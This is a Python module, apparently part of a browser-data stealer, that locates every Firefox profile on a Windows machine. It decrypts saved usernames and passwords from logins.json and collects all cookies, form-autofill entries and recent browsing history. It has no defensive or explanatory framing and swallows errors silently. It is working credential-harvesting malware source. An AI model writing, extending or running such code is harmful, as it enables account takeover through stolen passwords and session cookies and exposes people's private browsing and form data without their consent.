# browser_firefox.py
import os, json
from config import APPDATA
from db_reader import read_table, db_exists
from firefox_decrypt import FirefoxDecryptor

FIREFOX_PROFILES = os.path.join(APPDATA, "Mozilla", "Firefox", "Profiles")

def _profiles():
    if not os.path.isdir(FIREFOX_PROFILES):
        return []
    return [os.path.join(FIREFOX_PROFILES, d)
            for d in os.listdir(FIREFOX_PROFILES)
            if os.path.isdir(os.path.join(FIREFOX_PROFILES, d))]

def collect_firefox():
    out = {"name": "firefox", "profiles": []}
    for prof in _profiles():
        p = {"path": prof, "logins": [], "cookies": [], "autofill": [], "history": []}
        dec = FirefoxDecryptor(prof)
        ld = os.path.join(prof, "logins.json")
        if os.path.exists(ld):
            try:
                data = json.load(open(ld, "r", encoding="utf-8"))
                for lg in data.get("logins", []):
                    p["logins"].append({
                        "url": lg.get("hostname", ""),
                        "user": dec.decrypt(lg.get("encryptedUsername", "")),
                        "pass": dec.decrypt(lg.get("encryptedPassword", ""))
                    })
            except Exception:
                pass
        ck = os.path.join(prof, "cookies.sqlite")
        if db_exists(ck):
            for host, name_, val in read_table(
                ck, "SELECT host, name, value FROM moz_cookies"
            ):
                p["cookies"].append({"host": host, "name": name_, "value": val})
        af = os.path.join(prof, "formhistory.sqlite")
        if db_exists(af):
            for name_, val in read_table(
                af, "SELECT fieldname, value FROM moz_formhistory"
            ):
                p["autofill"].append({"name": name_, "value": val})
        hs = os.path.join(prof, "places.sqlite")
        if db_exists(hs):
            for url, title in read_table(
                hs, "SELECT url, title FROM moz_places ORDER BY last_visit_date DESC LIMIT 500"
            ):
                p["history"].append({"url": url, "title": title})
        out["profiles"].append(p)
    return out
